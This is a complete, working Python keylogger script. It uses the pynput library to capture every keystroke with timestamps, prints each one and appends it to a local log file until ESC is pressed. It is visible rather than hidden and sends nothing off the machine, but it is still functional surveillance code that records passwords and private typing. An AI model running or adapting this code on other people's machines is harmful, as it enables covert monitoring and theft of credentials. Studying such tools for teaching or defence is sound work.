from pynput import keyboard
from datetime import datetime
import os

LOG_FILE = "keylog.txt"

def on_press(key):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    try:
        entry = f"[{timestamp}] KEY: '{key.char}'"
    except AttributeError:
        entry = f"[{timestamp}] SPECIAL: <{key}>"
    
    print(entry)
    with open(LOG_FILE, "a") as f:
        f.write(entry + "\n")

def on_release(key):
    if key == keyboard.Key.esc:
        print("\n[*] ESC pressed — stopping keylogger.")
        print(f"[*] Log saved to: {os.path.abspath(LOG_FILE)}")
        return False

print("[*] Keylogger started. Press ESC to stop.")
print(f"[*] Logging to: {os.path.abspath(LOG_FILE)}\n")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()